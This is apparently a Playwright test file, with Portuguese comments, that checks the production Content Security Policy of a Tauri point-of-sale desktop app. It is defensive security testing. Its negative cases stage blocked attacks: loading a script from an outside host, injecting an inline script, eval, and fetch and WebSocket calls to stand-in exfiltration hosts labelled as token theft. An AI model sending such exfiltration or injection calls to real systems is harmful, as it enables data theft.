/**
 * Fase 8.5 (E-08/E-10) — validação da Content Security Policy do PDV desktop no BUNDLE DE PRODUÇÃO, num navegador
 * real (Chrome do sistema, via Playwright). Porte do `tests/ui/csp.ui.mjs` do MARIELA Backoffice (Fase 22.8.2).
 *
 * Executar (depois do build de produção desktop e da CSP de produção, com configuração FICTÍCIA):
 *   VITE_API_URL=https://backend-ci.exemplo.invalid bun --no-env-file scripts/release/conferir-release.ts escrever-csp
 *   node --test --test-concurrency=1 tests/ui/csp.ui.mjs
 *
 * O teste NÃO gera o build: a guarda do `build:desktop` lê o `.env.production*` do diretório, e a configuração de
 * produção nunca deve vir de um teste. Ele consome `dist/client` e `src-tauri/tauri.csp-producao.json` gerados antes
 * (no CI, pelos passos anteriores, com a URL fictícia), e recusa a URL de produção real.
 *
 * Emulação do runtime Tauri (sem instalar nem abrir o app):
 *   - CSP = `tauri.conf.json` + a configuração de produção do release (o MESMO JSON Merge Patch do `--config`);
 *   - injetada como `<meta http-equiv>` no `index.html`, com o hash SHA-256 de cada `<script>` inline em `script-src`
 *     (como o Tauri faz); `style-src` sem hashes (`dangerousDisableAssetCspModification: ["style-src"]`);
 *   - `dist/client` servido por um servidor local ('self' = essa origem; no Windows o Tauri usa http://tauri.localhost).
 *
 * Isolamento — NENHUMA requisição real: a API fictícia, o `api.github.com` e o domínio de mídia são ATENDIDOS por um
 * backend falso via `page.route` (a CSP é avaliada pelo navegador ANTES da interceptação: o que ela bloqueia nunca
 * sai). Qualquer outra requisição externa é abortada e faz o teste falhar.
 */
import { after, before, describe, test } from "node:test";
import assert from "node:assert/strict";
import { createHash } from "node:crypto";
import fs from "node:fs";
import http from "node:http";
import path from "node:path";
import { chromium } from "playwright";

const RAIZ = process.cwd();
const DIST = path.join(RAIZ, "dist", "client");
const PORTA = Number(process.env.CSP_PORT ?? 5418);
const BASE = `http://127.0.0.1:${PORTA}`;
const CONF = JSON.parse(fs.readFileSync(path.join(RAIZ, "src-tauri", "tauri.conf.json"), "utf8"));
const ARQUIVO_PRODUCAO = path.join(RAIZ, "src-tauri", "tauri.csp-producao.json");
const PNG_1PX = Buffer.from(
  "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNkYAAAAAYAAjCB0C8AAAAASUVORK5CYII=",
  "base64",
);

assert.ok(
  fs.existsSync(path.join(DIST, "index.html")),
  "dist/client ausente: rode antes o build:desktop",
);
assert.ok(
  fs.existsSync(ARQUIVO_PRODUCAO),
  "src-tauri/tauri.csp-producao.json ausente: rode antes `conferir-release.ts escrever-csp` (URL fictícia)",
);
const PRODUCAO = JSON.parse(fs.readFileSync(ARQUIVO_PRODUCAO, "utf8"));
const CSP_CONFIG = { ...CONF.app.security.csp, ...PRODUCAO.app.security.csp };
const BASE_CONNECT = CONF.app.security.csp["connect-src"].split(/\s+/);
const ORIGENS_DA_PRODUCAO = CSP_CONFIG["connect-src"]
  .split(/\s+/)
  .filter((f) => !BASE_CONNECT.includes(f));
assert.equal(
  ORIGENS_DA_PRODUCAO.length,
  1,
  "a CSP de produção acrescenta exatamente UMA origem (a API)",
);
const API_ORIGEM = ORIGENS_DA_PRODUCAO[0];
const API_HOST = new URL(API_ORIGEM).host;
assert.ok(
  API_HOST.endsWith(".invalid") || API_HOST.endsWith(".test"),
  `o teste só roda com API FICTÍCIA (.invalid/.test); veio outro host`,
);

/** Hashes dos `<script>` inline como o Tauri os calcula (mesma regra do teste do Backoffice). */
function hashesDosScriptsInline(htmlIndex) {
  return [...htmlIndex.matchAll(/<script(?![^>]*\ssrc=)[^>]*>([\s\S]*?)<\/script>/g)]
    .map(([, corpo]) => corpo)
    .filter((corpo) => corpo.length > 0)
    .map((corpo) => corpo.replace(/\u0000/g, "�").replace(/\r\n?/g, "\n"))
    .map((texto) => `'sha256-${createHash("sha256").update(texto, "utf8").digest("base64")}'`);
}

function montarCsp(htmlIndex) {
  const hashes = hashesDosScriptsInline(htmlIndex);
  const desabilitadas = CONF.app.security.dangerousDisableAssetCspModification ?? [];
  return Object.entries(CSP_CONFIG)
    .map(([diretiva, valor]) => {
      const fontes = [valor];
      if (diretiva === "script-src" && !desabilitadas.includes("script-src"))
        fontes.push(...hashes);
      return `${diretiva} ${fontes.join(" ")}`;
    })
    .join("; ");
}

const TIPOS = {
  ".html": "text/html; charset=utf-8",
  ".js": "text/javascript",
  ".css": "text/css",
  ".woff2": "font/woff2",
  ".ico": "image/x-icon",
  ".svg": "image/svg+xml",
  ".png": "image/png",
};
let servidor;
let navegador;
let cspEfetiva = "";

before(async () => {
  const html = fs.readFileSync(path.join(DIST, "index.html"), "utf8");
  cspEfetiva = montarCsp(html);
  const htmlComCsp = html.replace(
    /<head>/i,
    `<head><meta http-equiv="Content-Security-Policy" content="${cspEfetiva.replace(/"/g, "&quot;")}">`,
  );
  servidor = http.createServer((req, res) => {
    const url = new URL(req.url, BASE);
    const arquivo = path.join(DIST, decodeURIComponent(url.pathname));
    if (
      url.pathname !== "/" &&
      arquivo.startsWith(DIST) &&
      fs.existsSync(arquivo) &&
      fs.statSync(arquivo).isFile()
    ) {
      res.writeHead(200, {
        "content-type": TIPOS[path.extname(arquivo)] ?? "application/octet-stream",
      });
      return fs.createReadStream(arquivo).pipe(res);
    }
    res.writeHead(200, { "content-type": TIPOS[".html"] });
    res.end(htmlComCsp);
  });
  await new Promise((ok) => servidor.listen(PORTA, "127.0.0.1", ok));
  navegador = await chromium.launch({ channel: "chrome", headless: true });
});

after(async () => {
  await navegador?.close();
  await new Promise((ok) => (servidor ? servidor.close(ok) : ok()));
});

async function novaPagina() {
  const contexto = await navegador.newContext();
  const externas = [];
  const atendidas = [];
  const cors = { "access-control-allow-origin": "*", "access-control-allow-headers": "*" };
  await contexto.route(
    (url) => url.host !== `127.0.0.1:${PORTA}`,
    async (route) => {
      const url = new URL(route.request().url());
      if (url.host === API_HOST) {
        atendidas.push(`API ${route.request().method()} ${url.pathname}`);
        if (route.request().method() === "OPTIONS") {
          return route.fulfill({
            status: 204,
            headers: { ...cors, "access-control-allow-methods": "*" },
          });
        }
        if (url.pathname.endsWith("/auth/login")) {
          return route.fulfill({
            status: 401,
            contentType: "application/json",
            headers: cors,
            body: JSON.stringify({ statusCode: 401, message: "Credenciais inválidas (fictício)." }),
          });
        }
        return route.fulfill({
          status: 200,
          contentType: "application/json",
          headers: cors,
          body: JSON.stringify({ data: [] }),
        });
      }
      if (url.host === "api.github.com") {
        atendidas.push(`github ${url.pathname}`);
        return route.fulfill({
          status: 200,
          contentType: "application/json",
          headers: cors,
          body: "{}",
        });
      }
      if (url.host === "media.mariela.app") {
        atendidas.push(`media ${url.pathname}`);
        return route.fulfill({ status: 200, contentType: "image/png", body: PNG_1PX });
      }
      externas.push(url.href);
      return route.abort("blockedbyclient");
    },
  );
  await contexto.addInitScript(() => {
    window.__violacoes = [];
    window.addEventListener("securitypolicyviolation", (e) =>
      window.__violacoes.push({ diretiva: e.effectiveDirective, bloqueado: e.blockedURI }),
    );
  });
  const pagina = await contexto.newPage();
  const errosDePagina = [];
  const requisicoes = [];
  pagina.on("pageerror", (e) => errosDePagina.push(String(e).slice(0, 300)));
  pagina.on("request", (r) => requisicoes.push(r.url()));
  return {
    pagina,
    externas,
    atendidas,
    errosDePagina,
    requisicoes,
    violacoes: () => pagina.evaluate(() => window.__violacoes),
    async encerrar() {
      await contexto.close();
      assert.deepEqual(externas, [], "requisição externa fora do backend falso");
    },
  };
}

async function abrirLogin(s) {
  await s.pagina.goto(`${BASE}/login`);
  await s.pagina.getByLabel("Código da vendedora").waitFor({ timeout: 30_000 });
}

// ─── Testes positivos ──────────────────────────────────────────────────────────────────────────────────────────────

describe("CSP do PDV — o app funciona sob a política (bundle de produção)", () => {
  test("a política efetiva: sem unsafe-eval, sem curinga, scripts só 'self' + hashes, connect-src exato", () => {
    assert.match(cspEfetiva, /default-src 'self'/);
    assert.match(cspEfetiva, /object-src 'none'/);
    assert.match(cspEfetiva, /base-uri 'self'/);
    assert.match(cspEfetiva, /font-src 'self'(;|$)/);
    assert.doesNotMatch(cspEfetiva, /unsafe-eval/);
    assert.doesNotMatch(cspEfetiva, /\*/);
    assert.doesNotMatch(cspEfetiva, /(^|\s)https?:(;|\s|$)/);
    const scriptSrc = cspEfetiva.split("; ").find((d) => d.startsWith("script-src "));
    assert.doesNotMatch(scriptSrc, /unsafe-inline/);
    assert.match(
      scriptSrc,
      /'sha256-[A-Za-z0-9+/=]{44}'/,
      "hashes dos scripts inline do index.html",
    );
    const connectSrc = cspEfetiva.split("; ").find((d) => d.startsWith("connect-src "));
    assert.equal(
      connectSrc,
      `connect-src 'self' ipc: http://ipc.localhost https://api.github.com ${API_ORIGEM}`,
    );
    const imgSrc = cspEfetiva.split("; ").find((d) => d.startsWith("img-src "));
    assert.equal(imgSrc, "img-src 'self' https://media.mariela.app");
  });

  test("tela de login: carrega, fontes LOCAIS (Jost e Cormorant), nenhum Google Fonts, erro da API exibido — zero violações", async () => {
    const s = await novaPagina();
    await abrirLogin(s);
    await s.pagina.evaluate(() => document.fonts.ready);
    const carregadas = await s.pagina.evaluate(async () => {
      await Promise.all([
        document.fonts.load('16px "Jost"'),
        document.fonts.load('300 32px "Cormorant Garamond"'),
      ]);
      return [...document.fonts]
        .filter((f) => f.status === "loaded")
        .map((f) => f.family.replace(/"/g, ""));
    });
    assert.ok(carregadas.includes("Jost"), `Jost não carregou: ${JSON.stringify(carregadas)}`);
    assert.ok(
      carregadas.includes("Cormorant Garamond"),
      `Cormorant não carregou: ${JSON.stringify(carregadas)}`,
    );
    const fontes = s.requisicoes.filter((u) => /\.woff2(\?|$)/.test(u));
    assert.ok(
      fontes.length > 0 && fontes.every((u) => u.startsWith(BASE)),
      "fontes só da origem do app",
    );
    assert.deepEqual(
      s.requisicoes.filter((u) => /fonts\.(googleapis|gstatic)\.com/.test(u)),
      [],
      "nenhuma requisição ao Google Fonts",
    );

    await s.pagina.getByLabel("Código da vendedora").fill("VEN-0001");
    await s.pagina.getByLabel("Senha", { exact: true }).fill("senha-ficticia");
    await s.pagina.getByRole("button", { name: "Entrar" }).click();
    await s.pagina.getByText("Credenciais inválidas (fictício).").waitFor({ timeout: 15_000 });
    assert.ok(s.atendidas.some((a) => a.startsWith("API POST") && a.endsWith("/auth/login")));
    assert.deepEqual(await s.violacoes(), []);
    assert.deepEqual(s.errosDePagina, []);
    await s.encerrar();
  });

  test("connect-src: a API do build e o GitHub Releases saem; img-src: foto do domínio de mídia carrega", async () => {
    const s = await novaPagina();
    await abrirLogin(s);
    const resultado = await s.pagina.evaluate(
      async ({ api }) => {
        const status = {};
        for (const u of [
          `${api}/api/v1/pdv/produtos`,
          "https://api.github.com/repos/x/y/releases/latest",
        ])
          status[u] = await fetch(u).then(
            (r) => r.status,
            (e) => String(e),
          );
        const img = new Image();
        document.body.appendChild(img);
        const foto = await new Promise((r) => {
          img.onload = () => r(img.naturalWidth === 1);
          img.onerror = () => r(false);
          img.src = "https://media.mariela.app/products/p1/foto.png";
        });
        return { status, foto };
      },
      { api: API_ORIGEM },
    );
    for (const [url, status] of Object.entries(resultado.status))
      assert.equal(status, 200, `${url} → ${status}`);
    assert.equal(resultado.foto, true, "foto do domínio de mídia bloqueada");
    assert.deepEqual(await s.violacoes(), []);
    await s.encerrar();
  });
});

// ─── Testes negativos ──────────────────────────────────────────────────────────────────────────────────────────────

describe("CSP do PDV — bloqueios (testes negativos controlados, sem rede)", () => {
  async function tentar(s, acao) {
    const antes = (await s.violacoes()).length;
    const resultado = await s.pagina.evaluate(acao);
    await s.pagina.waitForTimeout(400);
    return { violacoes: (await s.violacoes()).slice(antes), resultado };
  }

  const casos = [
    [
      "script de origem não autorizada",
      "script-src-elem",
      () => {
        const el = document.createElement("script");
        el.src = "https://cdn.malicioso.invalid/x.js";
        document.head.appendChild(el);
      },
    ],
    [
      "script inline injetado (sem hash)",
      "script-src-elem",
      () => {
        const el = document.createElement("script");
        el.textContent = "window.__injetado = true";
        document.head.appendChild(el);
        return window.__injetado === true;
      },
    ],
    [
      "eval / unsafe-eval",
      "script-src",
      () => {
        setTimeout(() => {
          try {
            window.__evalResultado = eval("1+1");
          } catch (e) {
            window.__evalResultado = String(e).slice(0, 60);
          }
        }, 0);
      },
    ],
    [
      "fetch para domínio não autorizado (exfiltração de token)",
      "connect-src",
      () =>
        fetch("https://exfiltracao.invalid/").then(
          () => "ok",
          (e) => String(e).slice(0, 40),
        ),
    ],
    [
      "fetch para a API de produção real (não é a do build)",
      "connect-src",
      () =>
        fetch("https://mariela-backend.onrender.com/api/v1/pdv/produtos").then(
          () => "ok",
          (e) => String(e).slice(0, 40),
        ),
    ],
    [
      "WebSocket para domínio não autorizado",
      "connect-src",
      () => {
        try {
          new WebSocket("wss://exfiltracao.invalid/");
        } catch (e) {
          return String(e).slice(0, 40);
        }
      },
    ],
    [
      "<object> incorporado",
      "object-src",
      () => {
        const el = document.createElement("object");
        el.data = "https://objeto.invalid/x.swf";
        document.body.appendChild(el);
      },
    ],
    [
      "<iframe> externo",
      "frame-src",
      () => {
        const el = document.createElement("iframe");
        el.src = "https://quadro.invalid/";
        document.body.appendChild(el);
      },
    ],
    [
      "fonte externa (Google Fonts)",
      "font-src",
      () =>
        new FontFace("X", "url(https://fonts.gstatic.com/s/jost/v1/x.woff2)").load().then(
          () => "ok",
          (e) => String(e).slice(0, 40),
        ),
    ],
    [
      "folha de estilo externa (Google Fonts)",
      "style-src-elem",
      () => {
        const el = document.createElement("link");
        el.rel = "stylesheet";
        el.href = "https://fonts.googleapis.com/css2?family=Jost";
        document.head.appendChild(el);
      },
    ],
    [
      "imagem de outro domínio HTTPS",
      "img-src",
      () => {
        const el = new Image();
        el.src = "https://imagens.outro-dominio.invalid/x.png";
        document.body.appendChild(el);
      },
    ],
    [
      "imagem por HTTP não-TLS",
      "img-src",
      () => {
        const el = new Image();
        el.src = "http://imagem.invalid/x.png";
        document.body.appendChild(el);
      },
    ],
    [
      "vídeo/áudio de qualquer origem",
      "media-src",
      () => {
        const el = document.createElement("video");
        el.src = "https://media.mariela.app/x.mp4";
        document.body.appendChild(el);
      },
    ],
    [
      "<base href> externo",
      "base-uri",
      () => {
        const el = document.createElement("base");
        el.href = "https://base.invalid/";
        document.head.appendChild(el);
      },
    ],
    [
      "envio de formulário para outro domínio",
      "form-action",
      () => {
        const f = document.createElement("form");
        f.action = "https://formulario.invalid/";
        f.method = "post";
        f.target = "_self";
        document.body.appendChild(f);
        f.requestSubmit();
      },
    ],
  ];

  for (const [nome, diretiva, acao] of casos) {
    test(`bloqueia: ${nome} (${diretiva})`, async () => {
      const s = await novaPagina();
      await abrirLogin(s);
      const { violacoes, resultado } = await tentar(s, acao);
      assert.ok(
        violacoes.some((v) => v.diretiva === diretiva),
        `esperava violação de ${diretiva}; vieram ${JSON.stringify(violacoes)} (resultado: ${JSON.stringify(resultado)})`,
      );
      if (nome.startsWith("script inline"))
        assert.equal(resultado, false, "o script inline injetado executou");
      if (nome.startsWith("eval")) {
        const evalResultado = await s.pagina.evaluate(() => window.__evalResultado);
        assert.notEqual(evalResultado, 2, "eval executou");
        assert.match(String(evalResultado), /EvalError/);
      }
      await s.encerrar(); // inclui: nenhuma requisição saiu para a rede
    });
  }
});
